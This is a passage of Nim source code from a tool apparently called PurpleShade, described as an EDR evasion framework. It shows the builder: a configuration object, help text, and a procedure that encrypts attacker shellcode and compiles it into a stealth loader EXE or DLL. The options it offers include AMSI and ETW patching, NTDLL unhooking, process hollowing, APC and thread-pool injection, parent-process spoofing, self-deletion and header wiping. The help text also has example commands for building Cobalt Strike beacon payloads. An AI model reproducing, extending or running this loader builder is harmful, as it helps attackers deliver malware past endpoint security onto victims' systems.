# BUILDER MODE
#═══════════════════════════════════════════════════════════════

when not defined(LOADER):
  type
    OutputFormat = enum
      FormatEXE = "exe"
      FormatDLL = "dll"

    BuildConfig = object
      inputFile: string
      outputFile: string
      outputFormat: OutputFormat
      exportName: string        # DLL export function name
      domain: string
      username: string
      hostname: string
      killDate: string
      delay: int                # Execution delay in ms (0 = no delay)
      watermark: string
      # Evasion features (opt-in)
      amsiPatch: bool           # --amsi-patch
      etwPatch: bool            # --etw-patch (basic EtwEventWrite)
      etwFullPatch: bool        # --etw-full-patch (EtwEventWriteFull)
      etwTiDisable: bool        # --etw-ti-disable (NtTraceEvent + EtwNotificationRegister)
      traceBlind: bool          # --trace-blind (EtwEventWriteEx + EtwEventWriteTransfer)
      unhook: bool              # --unhook
      apiHammer: bool           # --api-hammer
      antiDebug: bool           # --anti-debug
      antiVM: bool              # --anti-vm
      # Syscall modes
      directSyscalls: bool      # --direct-syscalls
      indirectSyscalls: bool    # --indirect-syscalls
      exceptionDispatcher: bool # --exception-dispatcher (KiUserExceptionDispatcher bypass)
      debug: bool
      # Caro-Kann options
      caroKann: bool           # Enable Caro-Kann memory scan evasion (static decryptprotect.bin stub)
      caroInline: bool         # Inline Nim-based Caro-Kann with XOR32 encryption (module stomping compatible)
      caroSleep: int           # Sleep time in decryptor (ms)
      spawnProcess: string     # Spawn new process and inject (full path)
      injectProcess: string    # Inject into existing process (process name only)
      ppidParent: string       # --ppid-spoof <name> (default "explorer.exe" when flag used)
      blockNonMs: bool         # --block-non-ms-dlls
      # Shellcode encryption (mutually exclusive)
      aesEncrypt: bool         # AES-256-CTR encryption
      rc4Encrypt: bool         # RC4 stream cipher
      xorEncrypt: bool         # XOR encryption
      wordEncoding: bool       # English word array encoding
      # String obfuscation
      stringEncrypt: bool      # Compile-time string encryption
      # Execution methods
      enumMonitors: bool       # EnumDisplayMonitors callback
      enumFonts: bool          # EnumFontFamilies callback
      enumLocales: bool        # EnumSystemLocales callback
      enumChildWindows: bool   # EnumChildWindows callback
      enumUILanguages: bool    # EnumUILanguagesW callback
      timerCallback: bool      # CreateTimerQueueTimer callback (no CreateThread)
      wipeHeaders: bool        # Zero PE headers post-load
      selfDelete: bool         # Self-delete from disk via ADS rename
      callbackChain: bool      # Deep callback chain (14-level sequential - hardcoded)
      callbackChainDelay: int  # Total delay across all callbacks in ms (default: 0)
      tailCallChain: bool      # Tail-call chain (x64 ASM callstack spoofing via thread pool)
      threadHijack: bool       # Waiting Thread Hijacking
      processHollowing: bool   # Process Hollowing enabled
      hollowTarget: string     # Process Hollowing target path (optional override)
      moduleStomp: bool        # Module Stomping (self-injection)
      moduleStompDll: string   # DLL to stomp (default: combase.dll)
      fibers: bool             # Windows Fibers execution (user-mode threading)
      fibersManual: bool       # Manual fibers (stack pivot, no WinAPI)
      threadless: bool         # Threadless injection (export hooking + wait for trigger)
      # RWX hunting
      rwxHunt: bool            # RWX memory hunting injection (uses --inject-process)
      # CoE wrapper
      coeWrapper: bool         # --coe-wrapper (Continuation of Execution wrapper)
      # Pool Party TP_WAIT injection
      poolPartyWait: bool      # Pool Party TP_WAIT (IoCompletion + Thread Pool)
      # Worker Factory injection (9.7/10 stealth)
      workerFactory: bool      # Worker Factory injection (hijacks thread pool)
      # TP_TIMER injection (9/10 stealth)
      tpTimer: bool            # TP_TIMER injection (thread pool timer callbacks)
      # Early Cascade injection (Shim Engine callback hijack)
      earlyCascade: bool       # Early Cascade injection (pre-EDR shellcode execution)
      # Transacted Hollowing (NTFS transaction section mapping)
      transactedHollowing: bool  # Transacted Hollowing injection
      transactedTarget: string   # Target process path (optional, default: svchost.exe)
      # Thread Name-Calling (thread naming write primitive)
      threadNameCalling: bool    # Thread Name-Calling injection (no VirtualAllocEx/WriteProcessMemory)
      # Early Bird APC (suspended process + APC queue)
      earlyBird: bool            # Early Bird APC injection (pre-EDR APC on main thread)
      # Brute Ratel RtlExitUserThread-compatible loader tail
      exitRtl: bool              # Loader tail uses RtlExitUserThread(0) instead of returning (preserves badger's spawned child thread)
      # Call stack spoofing
      stackSpoof: bool         # --stack-spoof (fabricate legitimate call stacks)
      stackProfile: string     # --stack-profile (wmi|rpc|svchost) default: wmi
      # Hardware breakpoint syscalls
      hwbpSyscalls: bool       # --hwbp-syscalls (no syscall instruction in code)
      # IAT Hashing
      iatHashing: bool         # --iat-hashing (runtime API hashing for clean IAT)

  proc printHelp() =
    echo """
PurpleShade - Single-File EDR Evasion Framework

Usage:
  purpleshade build [options] -i <shellcode> -o <output>
  purpleshade help

Build Options:
  -i, --input FILE          Input shellcode file (required)
  -o, --output FILE         Output file (required)
  --dll                     Build as DLL instead of EXE (default: EXE)
  --export-name NAME        DLL export function name (default: Run)

Guardrails (auto-enabled when specified):
  --domain DOMAIN           Restrict to specific domain (enables guardrails)
  --username USER           Restrict to specific username (enables guardrails)
  --hostname HOST           Restrict to specific hostname (enables guardrails)
  --kill-date YYYY-MM-DD    Set expiration date (enables guardrails)
  --delay MS                Execution delay in ms (default: 3000)
  --watermark TEXT          Payload identifier (default: auto)

  Note: Guardrails are OFF by default for better OpSec (no environment checks).
        They auto-enable when you specify domain/username/hostname/kill-date.
        Use --no-guardrails to force disable even when values are set.

Enable Features:
  --direct-syscalls         Use direct syscalls (Hell's Gate)
  --indirect-syscalls       Use indirect syscalls (Halo's Gate - jump to NTDLL)
  --exception-dispatcher    Use exception dispatcher bypass (KiUserExceptionDispatcher hook + hardware breakpoints)
  --stack-spoof             Fabricate legitimate call stacks (WMI/RPC/Svchost) for critical syscalls
  --stack-profile PROFILE   Call stack profile: wmi (default), rpc, svchost
  --hwbp-syscalls           Hardware breakpoint syscalls (no syscall instruction in binary)
  --debug                   Enable debug output (shows console, verbose logging)

ETW Bypass Techniques (for detection engineering):
  --etw-patch               Patch EtwEventWrite (basic ETW bypass)
  --etw-full-patch          Patch EtwEventWriteFull (additional ETW function)
  --etw-ti-disable          Patch NtTraceEvent + EtwNotificationRegister (syscall level)
  --trace-blind             Patch EtwEventWriteEx + EtwEventWriteTransfer (extended coverage)

Caro-Kann Memory Scan Evasion:
  --caro-kann               Enable Caro-Kann two-stage injection (evades kernel scans)
  --caro-sleep MS           Decryptor sleep time in ms (default: 10000)
  --caro-inline             [EXPERIMENTAL] Runtime polymorphic XOR32 stub (17 technique combos)
  --spawn-process PATH      Spawn new process and inject (e.g., C:\Windows\System32\notepad.exe)
  --inject-process NAME     Inject into existing process (e.g., notepad.exe)
  --ppid-spoof [process]    Spoof parent PID of spawned process (default: explorer.exe)
  --block-non-ms-dlls       Block non-Microsoft DLLs from loading in spawned process
                            WARNING: Blocks ALL non-MS DLLs including OpenSSL, crypto libs
                            May break C2 agents that depend on third-party libraries
                            Use with pure in-memory payloads or Windows-native API payloads only

RWX Memory Hunting (Stealth Injection):
  --rwx-hunt                Enable RWX hunting - inject into existing RWX memory (no new RWX allocation!)
                            Use --inject-process to specify target (default: OneDrive.exe)
                            Scans ALL processes with matching name to find one with RWX region

Continuation of Execution Wrapper:
  --coe-wrapper             Enable CoE wrapper - prevents shellcode return crashes
                            Adds 7-byte wrapper (call + infinite loop) to prevent thread hijacking crashes
                            Required for some Cobalt Strike beacons with --thread-hijack/--worker-factory

Advanced Injection Techniques:
  --thread-hijack           Waiting Thread Hijacking (WTH) - hijack thread pool worker
  --process-hollowing [PATH]  Process Hollowing - write to entry point (default: svchost.exe)
  --module-stomping [DLL]   Module Stomping - map DLL, stomp entry point (default: combase.dll)
  --pool-party-wait         Pool Party TP_WAIT - IoCompletion + Thread Pool (8/10 stealth)
  --worker-factory          Worker Factory injection - hijack thread pool StartRoutine (9.7/10 stealth)
  --tp-timer                TP_TIMER injection - thread pool timer callbacks (9/10 stealth)
  --early-cascade           Early Cascade - Shim Engine callback hijack (pre-EDR execution)
  --transacted-hollowing [PATH]  Transacted Hollowing - NTFS transaction section mapping (default: svchost.exe)
  --thread-name-inject      Thread Name-Calling - thread naming API as write primitive (stealth 9.5/10)
  --early-bird              Early Bird APC - suspended process + APC queue (pre-EDR execution)

Loader Tail (Brute Ratel compatibility):
  --exit-rtl                Exit loader via RtlExitUserThread(0) instead of returning from main()
                            Required for Brute Ratel payloads using RtlExitUserThread exit mode
                            (keeps badger's spawned child thread alive after loader thread exits).
                            Incompatible with --thread-hijack, --thread-name-inject, --early-bird,
                            --fibers, --fibers-manual.

Shellcode Encryption (mutually exclusive - choose one or none):
  --aes-encrypt             AES-256-CTR encryption (strong, requires nimcrypto)
  --rc4-encrypt             RC4 stream cipher (fast, lightweight)
  --xor-encrypt             XOR encryption with random key (simplest)
  --word-encoding           English word array encoding (entropy reduction)
  (Default: no encryption - plain shellcode embed)

Obfuscation Techniques (opt-in):
  --string-encrypt          Compile-time string encryption (XOR per-string keys)

Execution Methods (opt-in):
  --fibers                  Windows Fibers execution (user-mode threading - local only)
  --threadless              Threadless injection (export hooking + wait for trigger - remote only)
  --enum-monitors           EnumDisplayMonitors callback execution (display enumeration - local only)
  --enum-fonts              EnumFontFamilies callback execution (font enumeration - local only)
  --enum-locales            EnumSystemLocales callback execution (locale enumeration - local only)
  --enum-child-windows      EnumChildWindows callback execution (desktop children - local only)
  --enum-ui-languages       EnumUILanguagesW callback execution (UI language enum - local only)
  --timer-callback          CreateTimerQueueTimer callback (no CreateThread - local only)
  --wipe-headers            Zero PE headers post-load (blinds memory forensics tools)
  --self-delete             Self-delete from disk via ADS rename while running
  --callback-chain          Deep callback chain execution (14-level sequential chain - local only)
  --chain-depth <N>         Set callback chain depth (default: 14, max: 20)
  --tail-call-chain         Tail-call chain execution (FFI to ThreadPoolExecChain ASM - 3 real API chains - local only)

Disable Features:
  --no-amsi                 Disable AMSI bypass
  --no-etw                  Disable ETW patching
  --no-unhook               Disable NTDLL unhooking
  --no-api-hammer           Disable API hammering
  --no-anti-debug           Disable anti-debugging
  --no-anti-vm              Disable anti-VM checks
  --no-guardrails           Force disable guardrails (even if domain/user/host set)

Examples:
  # Basic EXE payload - no guardrails, maximum stealth
  purpleshade build -i beacon.bin -o payload.exe

  # DLL payload with custom export name
  purpleshade build -i beacon.bin -o payload.dll --dll --export-name MyFunction
  # Use with: rundll32.exe payload.dll,MyFunction

  # Indirect syscalls (Halo's Gate) for EDR evasion
  purpleshade build -i beacon.bin -o payload.exe --indirect-syscalls

  # Domain-restricted payload (guardrails auto-enabled)
  purpleshade build -i beacon.bin -o payload.exe --domain CORP --kill-date 2026-12-31

  # Full stealth: indirect syscalls + custom DLL export
  purpleshade build -i beacon.bin -o stealthy.dll --dll --export-name Update --indirect-syscalls

  # Minimal (no evasion features)
  purpleshade build -i beacon.bin -o minimal.exe --no-amsi --no-etw
"""

  # Embed source code at compile-time (for self-replication)
  # Path is relative to the compiled file (purpleshade_single.nim in root)
  const EMBEDDED_SOURCE = staticRead("purpleshade_single.nim")

  proc buildPayload(config: BuildConfig) =
    echo "[*] PurpleShade Builder"
    echo ""

    # Validate configuration
    let callbackCount = (if config.enumMonitors: 1 else: 0) +
                        (if config.enumFonts: 1 else: 0) +
                        (if config.enumLocales: 1 else: 0) +
                        (if config.enumChildWindows: 1 else: 0) +
                        (if config.enumUILanguages: 1 else: 0) +
                        (if config.timerCallback: 1 else: 0) +
                        (if config.callbackChain: 1 else: 0) +
                        (if config.tailCallChain: 1 else: 0)
    if callbackCount > 1:
      echo "[!] Error: Only one callback execution method can be used at a time"
      echo "    Choose one of: --enum-monitors, --enum-fonts, --enum-locales, --enum-child-windows, --enum-ui-languages, --timer-callback, --callback-chain, --tail-call-chain"
      quit(1)

    # Validate HWBP syscalls mutual exclusivity
    if config.hwbpSyscalls and (config.directSyscalls or config.indirectSyscalls or config.stackSpoof):
      echo "[!] Error: --hwbp-syscalls cannot be combined with --direct-syscalls, --indirect-syscalls, or --stack-spoof"
      echo "    HWBP syscalls is a standalone dispatch mode"
      quit(1)

    # Validate Early Cascade requirements
    if config.earlyCascade:
      if config.spawnProcess == "":
        echo "[!] Error: --early-cascade requires --spawn-process"
        echo "    Early Cascade is a remote injection technique that needs a suspended process"
        quit(1)
      # Check incompatible local-only methods
      if config.fibers or config.fibersManual or config.moduleStomp or
         config.callbackChain or config.tailCallChain or
         config.enumMonitors or config.enumFonts or config.enumLocales or
         config.enumChildWindows or config.enumUILanguages or config.timerCallback:
        echo "[!] Error: --early-cascade is incompatible with local-only execution methods"
        echo "    Early Cascade is a remote injection technique (Shim Engine callback hijack)"
        quit(1)
      if config.threadHijack or config.workerFactory or config.poolPartyWait or
         config.tpTimer or config.threadNameCalling or config.transactedHollowing or
         config.processHollowing or config.earlyBird:
        echo "[!] Error: --early-cascade is incompatible with other injection dispatch methods"
        echo "    Choose one: --early-cascade, --early-bird, --thread-name-inject, --transacted-hollowing, --thread-hijack, --worker-factory, --pool-party-wait, --tp-timer, --process-hollowing"
        quit(1)

    # Validate Transacted Hollowing requirements
    if config.transactedHollowing:
      # Check incompatible local-only methods
      if config.fibers or config.fibersManual or config.moduleStomp or
         config.callbackChain or config.tailCallChain or
         config.enumMonitors or config.enumFonts or config.enumLocales or
         config.enumChildWindows or config.enumUILanguages or config.timerCallback:
        echo "[!] Error: --transacted-hollowing is incompatible with local-only execution methods"
        quit(1)
      if config.threadHijack or config.workerFactory or config.poolPartyWait or
         config.tpTimer or config.earlyCascade or config.processHollowing or
         config.threadNameCalling or config.earlyBird:
        echo "[!] Error: --transacted-hollowing is incompatible with other injection dispatch methods"
        echo "    Choose one: --transacted-hollowing, --process-hollowing, --early-cascade, --early-bird, --thread-name-inject, --thread-hijack, --worker-factory, --pool-party-wait, --tp-timer"
        quit(1)

    # Validate Thread Name-Calling requirements
    if config.threadNameCalling:
      if config.spawnProcess == "":
        echo "[!] Error: --thread-name-inject requires --spawn-process"
        echo "    Thread Name-Calling is a remote injection technique using thread naming API"
        quit(1)
      if config.fibers or config.fibersManual or config.moduleStomp or
         config.callbackChain or config.tailCallChain or
         config.enumMonitors or config.enumFonts or config.enumLocales or
         config.enumChildWindows or config.enumUILanguages or config.timerCallback:
        echo "[!] Error: --thread-name-inject is incompatible with local-only execution methods"
        quit(1)
      if config.threadHijack or config.workerFactory or config.poolPartyWait or
         config.tpTimer or config.earlyCascade or config.transactedHollowing or
         config.processHollowing or config.earlyBird:
        echo "[!] Error: --thread-name-inject is incompatible with other injection dispatch methods"
        echo "    Choose one: --thread-name-inject, --early-cascade, --early-bird, --transacted-hollowing, --thread-hijack, --worker-factory, --pool-party-wait, --tp-timer"
        quit(1)

    # Validate Early Bird requirements
    if config.earlyBird:
      if config.spawnProcess == "":
        echo "[!] Error: --early-bird requires --spawn-process"
        echo "    Early Bird queues an APC on the main thread of a suspended child process"
        quit(1)
      if config.fibers or config.fibersManual or config.moduleStomp or
         config.callbackChain or config.tailCallChain or
         config.enumMonitors or config.enumFonts or config.enumLocales or
         config.enumChildWindows or config.enumUILanguages or config.timerCallback:
        echo "[!] Error: --early-bird is incompatible with local-only execution methods"
        echo "    Early Bird is a remote injection technique (suspended process + APC queue)"
        quit(1)
      if config.threadHijack or config.workerFactory or config.poolPartyWait or
         config.tpTimer or config.earlyCascade or config.transactedHollowing or
         config.processHollowing or config.threadNameCalling:
        echo "[!] Error: --early-bird is incompatible with other injection dispatch methods"
        echo "    Choose one: --early-bird, --early-cascade, --thread-name-inject, --transacted-hollowing, --thread-hijack, --worker-factory, --pool-party-wait, --tp-timer, --process-hollowing"
        quit(1)
      if config.caroInline:
        echo "[!] Error: --early-bird is incompatible with --caro-inline"
        echo "    The polymorphic Caro-Inline stub calls NtProtectVirtualMemory"
        echo "    from within the APC context of LdrpInitialize, which is"
        echo "    unreliable that early in process init. Use --caro-kann instead"
        echo "    (egg-patched static stub; the loader pre-flips the shellcode"
        echo "    region to RWX so the stub only sleeps → decrypts → jmps)."
        quit(1)

    # Validate --exit-rtl (Brute Ratel RtlExitUserThread-compatible loader tail)
    if config.exitRtl:
      # WTH/Thread Name-Calling hijack a legitimate thread that other code owns -
      # killing it mid-work via RtlExitUserThread corrupts the host process
      if config.threadHijack:
        echo "[!] Error: --exit-rtl is incompatible with --thread-hijack"
        echo "    WTH hijacks a legitimate thread pool worker; calling RtlExitUserThread"
        echo "    would terminate that thread mid-wait and crash the host process."
        quit(1)
      if config.threadNameCalling:
        echo "[!] Error: --exit-rtl is incompatible with --thread-name-inject"
        echo "    Thread Name-Calling hijacks an existing thread via the thread naming API;"
        echo "    calling RtlExitUserThread on it corrupts the target process."
        quit(1)
      # Early Bird runs the shellcode inside LdrpInitialize while the loader lock is held;
      # RtlExitUserThread on that thread deadlocks or crashes the spawned child.
      if config.earlyBird:
        echo "[!] Error: --exit-rtl is incompatible with --early-bird"
        echo "    Early Bird executes the APC during LdrpInitialize while the loader"
        echo "    lock is held; RtlExitUserThread in that context is unsafe."
        quit(1)
      # Fibers swap stacks away from the OS thread - RtlExitUserThread has no well-defined
      # semantics once the caller is running on a fiber stack.
      if config.fibers or config.fibersManual:
        echo "[!] Error: --exit-rtl is incompatible with --fibers / --fibers-manual"
        echo "    Fibers detach execution from the native thread; RtlExitUserThread"
        echo "    does not play well with a fiber-owned stack."
        quit(1)

    # Validate PPID spoofing and Block non-MS DLLs require spawn target
    if (config.ppidParent != "" or config.blockNonMs) and config.spawnProcess == "" and not config.processHollowing and not config.transactedHollowing:
      echo "[!] --ppid-spoof and --block-non-ms-dlls require --spawn-process or --process-hollowing"
      quit(1)

    # Read shellcode
    if not fileExists(config.inputFile):
      echo &"[!] Input file not found: {config.inputFile}"
      quit(1)

    let shellcode = readFile(config.inputFile)
    echo &"[+] Loaded shellcode: {shellcode.len} bytes"

    # Generate random key (used by all encryption modes)
    randomize()
    let key = generateRandomBytes(32)
    let iv = generateRandomBytes(16)

    # Encrypt shellcode based on selected mode
    var encrypted: seq[byte]
    var encoded: string
    var keyHex = ""
    var ivHex = ""

    if config.aesEncrypt:
      echo "[*] Encrypting shellcode with AES-256-CTR..."
      var keyArray: array[32, byte]
      var ivArray: array[16, byte]
      for i in 0..<32: keyArray[i] = key[i]
      for i in 0..<16: ivArray[i] = iv[i]

      encrypted = aesEncrypt(cast[seq[byte]](shellcode), keyArray, ivArray)
      encoded = encode(encrypted)

      # Convert key/IV to hex strings
      for b in key: keyHex.add &"{b:02x}"
      for b in iv: ivHex.add &"{b:02x}"

      echo &"[+] AES encrypted: {encrypted.len} bytes"

    elif config.rc4Encrypt:
      echo "[*] Encrypting shellcode with RC4..."
      encrypted = rc4Encrypt(cast[seq[byte]](shellcode), key)
      encoded = encode(encrypted)

      # Only need key for RC4
      for b in key: keyHex.add &"{b:02x}"

      echo &"[+] RC4 encrypted: {encrypted.len} bytes"

    elif config.xorEncrypt:
      echo "[*] Encrypting shellcode with XOR..."
      # Use first 16 bytes of key for XOR
      let xorKey = key[0..<16]
      encrypted = xorShellcodeEncrypt(cast[seq[byte]](shellcode), xorKey)
      encoded = encode(encrypted)

      # Store XOR key
      for b in xorKey: keyHex.add &"{b:02x}"

      echo &"[+] XOR encrypted: {encrypted.len} bytes"

    elif config.wordEncoding:
      echo "[*] Encoding shellcode as English words..."
      # Word encoding doesn't use traditional encryption
      encoded = wordEncode(cast[seq[byte]](shellcode))

      echo &"[+] Word encoded: {encoded.len} chars ({encoded.split(\" \").len} words)"

    else:
      # No encryption - just base64 encode the plain shellcode
      echo "[*] No encryption - embedding plain shellcode"
      encrypted = cast[seq[byte]](shellcode)
      encoded = encode(encrypted)

      echo &"[+] Plain shellcode: {encrypted.len} bytes"

    # Generate watermark
    let watermark = if config.watermark != "": config.watermark
                    else: &"PS-{now().format(\"yyyyMMdd\")}-{rand(1000..9999)}"

    echo &"[*] Watermark: {watermark}"

    # Use embedded source code (read at compile-time)
    let ownSource = EMBEDDED_SOURCE

    # Generate compile flags
    # Manual fibers + caro-inline requires --opt:none (compiler optimizations break it)
    # All other combinations use optimized flags
    var compileFlags: string
    if config.fibersManual and config.caroInline:
      compileFlags = "-d:LOADER -d:strip --opt:none --passL:-s"
      when defined(VERBOSE):
        echo "[*] Using --opt:none for manual fibers + caro-inline (optimization workaround)"
    else:
      compileFlags = "-d:LOADER -d:release -d:strip --opt:size --passL:-s"

    # Handle output format
    case config.outputFormat:
    of FormatDLL:
      # DLL-specific flags - static link everything to avoid missing dependencies
      compileFlags.add " --app:lib -d:DLL_OUTPUT"
      compileFlags.add " --passL:-static-libgcc --passL:-static-libstdc++"
      # DLLs don't use --app:gui
    of FormatEXE:
      # Only add --app:gui if NOT in debug mode (debug needs console output)
      if not config.debug:
        compileFlags.add " --app:gui"

    # Evasion features (opt-in)
    if config.amsiPatch: compileFlags.add " -d:amsiPatch"
    if config.etwPatch: compileFlags.add " -d:etwPatch"
    if config.etwFullPatch: compileFlags.add " -d:etwFullPatch"
    if config.etwTiDisable: compileFlags.add " -d:etwTiDisable"
    if config.traceBlind: compileFlags.add " -d:traceBlind"
    if config.unhook: compileFlags.add " -d:unhook"
    if config.apiHammer: compileFlags.add " -d:apiHammer"
    if config.antiDebug: compileFlags.add " -d:antiDebug"
    if config.antiVM: compileFlags.add " -d:antiVM"
    # Guardrails enabled when domain/username/hostname are set
    if config.domain != "" or config.username != "" or config.hostname != "":
      compileFlags.add " -d:useGuardrails"
    # Kill date enabled when set
    if config.killDate != "":
      compileFlags.add " -d:useKillDate"
    # Syscall modes
    if config.directSyscalls: compileFlags.add " -d:useDirect"
    if config.indirectSyscalls: compileFlags.add " -d:useIndirect"
    if config.exceptionDispatcher: compileFlags.add " -d:useExceptionDispatcher"
    if config.stackSpoof:
      compileFlags.add " -d:stackSpoof"
      if config.debug: compileFlags.add " -d:STACK_SPOOF_DEBUG"
    if config.hwbpSyscalls: compileFlags.add " -d:useHwbp"
    if config.caroKann: compileFlags.add " -d:caroKann"
    if config.caroInline: compileFlags.add " -d:caroInline"
    if config.blockNonMs: compileFlags.add " -d:blockNonMs"
    # RWX hunting
    if config.rwxHunt: compileFlags.add " -d:rwxHunt"
    # CoE wrapper
    if config.coeWrapper: compileFlags.add " -d:coeWrapper"
    # Pool Party TP_WAIT injection
    if config.poolPartyWait:
      compileFlags.add " -d:poolPartyWait"
      if config.debug: compileFlags.add " -d:debugPoolParty"
    # Worker Factory injection
    if config.workerFactory:
      compileFlags.add " -d:workerFactory"
    # TP_TIMER injection
    if config.tpTimer:
      compileFlags.add " -d:tpTimer"
    # Early Cascade injection
    if config.earlyCascade:
      compileFlags.add " -d:earlyCascade"
    # Transacted Hollowing injection
    if config.transactedHollowing:
      compileFlags.add " -d:transactedHollowing"
    # Thread Name-Calling injection
    if config.threadNameCalling:
      compileFlags.add " -d:threadNameCalling"
    # Early Bird APC injection
    if config.earlyBird:
      compileFlags.add " -d:earlyBird"
    # Brute Ratel RtlExitUserThread-compatible loader tail
    if config.exitRtl:
      compileFlags.add " -d:exitRtl"
    # Shellcode encryption modes
    if config.aesEncrypt: compileFlags.add " -d:aesEncrypt"
    if config.rc4Encrypt: compileFlags.add " -d:rc4Encrypt"
    if config.xorEncrypt: compileFlags.add " -d:xorEncrypt"
    if config.wordEncoding: compileFlags.add " -d:wordEncoding"
    # String obfuscation
    if config.stringEncrypt: compileFlags.add " -d:stringEncrypt"
    # Execution methods
    if config.fibers: compileFlags.add " -d:useFibers"
    if config.fibersManual: compileFlags.add " -d:useFibersManual"
    if config.threadless: compileFlags.add " -d:useThreadless"
    if config.enumMonitors: compileFlags.add " -d:enumMonitors"
    if config.enumFonts: compileFlags.add " -d:enumFonts"
    if config.enumLocales: compileFlags.add " -d:enumLocales"
    if config.enumChildWindows: compileFlags.add " -d:enumChildWindows"
    if config.enumUILanguages: compileFlags.add " -d:enumUILanguages"
    if config.timerCallback: compileFlags.add " -d:timerCallback"
    if config.wipeHeaders: compileFlags.add " -d:wipeHeaders"
    if config.selfDelete: compileFlags.add " -d:selfDelete"
    if config.callbackChain: compileFlags.add " -d:callbackChain"
    if config.tailCallChain: compileFlags.add " -d:tailCallChain"
    if config.threadHijack: compileFlags.add " -d:threadHijack"
    if config.processHollowing: compileFlags.add " -d:processHollowing"
    if config.moduleStomp: compileFlags.add " -d:moduleStomp"
    if config.iatHashing: compileFlags.add " -d:iatHashing"
    if config.debug: compileFlags.add " -d:VERBOSE"

    # Instead of passing via -d flags (which hits command line limits),
    # we inject the constants directly into the source code
    var modifiedSource = ownSource

    # Replace the strdefine placeholders with actual const declarations
    modifiedSource = modifiedSource.replace(
      "const EMBEDDED_SHELLCODE {.strdefine.} = \"\"",
      &"const EMBEDDED_SHELLCODE = \"\"\"{encoded}\"\"\""
    )
    modifiedSource = modifiedSource.replace(
      "const EMBEDDED_KEY_STR {.strdefine.} = \"\"",
      &"const EMBEDDED_KEY_STR = \"{keyHex}\""
    )
    modifiedSource = modifiedSource.replace(
      "const EMBEDDED_IV_STR {.strdefine.} = \"\"",
      &"const EMBEDDED_IV_STR = \"{ivHex}\""
    )
    modifiedSource = modifiedSource.replace(
      "const TARGET_DOMAIN {.strdefine.} = \"\"",
      &"const TARGET_DOMAIN = \"{config.domain}\""
    )
    modifiedSource = modifiedSource.replace(
      "const TARGET_USERNAME {.strdefine.} = \"\"",
      &"const TARGET_USERNAME = \"{config.username}\""
    )
    modifiedSource = modifiedSource.replace(
      "const TARGET_HOSTNAME {.strdefine.} = \"\"",
      &"const TARGET_HOSTNAME = \"{config.hostname}\""
    )
    modifiedSource = modifiedSource.replace(
      "const KILL_DATE {.strdefine.} = \"\"",
      &"const KILL_DATE = \"{config.killDate}\""
    )
    modifiedSource = modifiedSource.replace(
      "const EXECUTION_DELAY {.intdefine.} = 0",
      &"const EXECUTION_DELAY = {config.delay}"
    )
    modifiedSource = modifiedSource.replace(
      "const WATERMARK {.strdefine.} = \"PURPLESHADE\"",
      &"const WATERMARK = \"{watermark}\""
    )
    modifiedSource = modifiedSource.replace(
      "const CARO_SLEEP_MS {.intdefine.} = 10000",
      &"const CARO_SLEEP_MS = {config.caroSleep}"
    )
    modifiedSource = modifiedSource.replace(
      "const CALLBACK_CHAIN_DELAY {.intdefine.} = 0",
      &"const CALLBACK_CHAIN_DELAY = {config.callbackChainDelay}"
    )
    # Process Hollowing / Transacted Hollowing spawn their own process via HOLLOW_TARGET_PATH, so don't set SPAWN_PROCESS_PATH
    let spawnPath = if config.processHollowing or config.transactedHollowing: "" else: config.spawnProcess
    modifiedSource = modifiedSource.replace(
      "const SPAWN_PROCESS_PATH {.strdefine.} = \"\"",
      &"const SPAWN_PROCESS_PATH = \"\"\"{spawnPath}\"\"\""
    )
    let ppidParent = if config.ppidParent != "": config.ppidParent else: ""
    modifiedSource = modifiedSource.replace(
      "const PPID_PARENT_NAME {.strdefine.} = \"\"",
      &"const PPID_PARENT_NAME = \"\"\"{ppidParent}\"\"\""
    )
    modifiedSource = modifiedSource.replace(
      "const INJECT_PROCESS_NAME {.strdefine.} = \"\"",
      &"const INJECT_PROCESS_NAME = \"\"\"{config.injectProcess}\"\"\""
    )
    # Process Hollowing / Transacted Hollowing target (use spawn process if available, otherwise default to svchost.exe)
    let hollowTargetPath = if config.hollowTarget != "": config.hollowTarget
                           elif config.transactedTarget != "": config.transactedTarget
                           elif config.spawnProcess != "": config.spawnProcess
                           else: "C:\\Windows\\System32\\svchost.exe"
    modifiedSource = modifiedSource.replace(
      "const HOLLOW_TARGET_PATH {.strdefine.} = \"\"",
      &"const HOLLOW_TARGET_PATH = \"\"\"{hollowTargetPath}\"\"\""
    )
    # Module Stomping DLL (default to combase.dll if not specified)
    let moduleStompDll = if config.moduleStompDll != "": config.moduleStompDll
                         else: "C:\\Windows\\System32\\combase.dll"
    modifiedSource = modifiedSource.replace(
      "const MODULE_STOMP_DLL {.strdefine.} = \"\"",
      &"const MODULE_STOMP_DLL = \"\"\"{moduleStompDll}\"\"\""
    )
    # RWX hunting target - uses --inject-process (default to OneDrive.exe if not specified)
    let rwxTargetProcess = if config.injectProcess != "": config.injectProcess
                           else: "OneDrive.exe"
    modifiedSource = modifiedSource.replace(
      "const RWX_TARGET_PROCESS {.strdefine.} = \"OneDrive.exe\"",
      &"const RWX_TARGET_PROCESS = \"\"\"{rwxTargetProcess}\"\"\""
    )
    modifiedSource = modifiedSource.replace(
      "const dllExportName {.strdefine: \"EXPORT_NAME\".} = \"Run\"",
      &"const dllExportName = \"{config.exportName}\""
    )

    # Write temporary source file with injected constants
    let tempSource = getTempDir() / "purpleshade_temp.nim"
    writeFile(tempSource, modifiedSource)

    echo "[*] Compiling payload..."
    let compileCmd = &"nim c {compileFlags} -o:\"{config.outputFile}\" \"{tempSource}\""

    when defined(VERBOSE):
      echo &"[*] Compile command: {compileCmd}"

    let (output, exitCode) = execCmdEx(compileCmd)

    if exitCode != 0:
      echo "[!] Compilation failed:"
      echo output
      removeFile(tempSource)
      quit(1)

    # Clean up
    removeFile(tempSource)

    echo ""
    echo &"[+] Payload created: {config.outputFile}"
    echo &"[+] Watermark: {watermark}"
    echo ""
    echo "Features enabled:"
    echo &"  Direct syscalls: {config.directSyscalls}"
    echo &"  Indirect syscalls: {config.indirectSyscalls}"
    echo &"  HWBP syscalls: {config.hwbpSyscalls}"
    echo &"  Pool Party TP_WAIT: {config.poolPartyWait}"
    echo &"  Worker Factory: {config.workerFactory}"
    echo &"  TP_TIMER: {config.tpTimer}"
    echo &"  Early Cascade: {config.earlyCascade}"
    echo &"  Transacted Hollowing: {config.transactedHollowing}"
    echo &"  Thread Name-Calling: {config.threadNameCalling}"
    echo &"  Early Bird APC: {config.earlyBird}"
    echo &"  Exit via RtlExitUserThread: {config.exitRtl}"
    echo &"  Caro-Kann evasion: {config.caroKann}"
    if config.caroKann:
      echo &"    Sleep time: {config.caroSleep}ms"
    echo &"  Enum child windows: {config.enumChildWindows}"
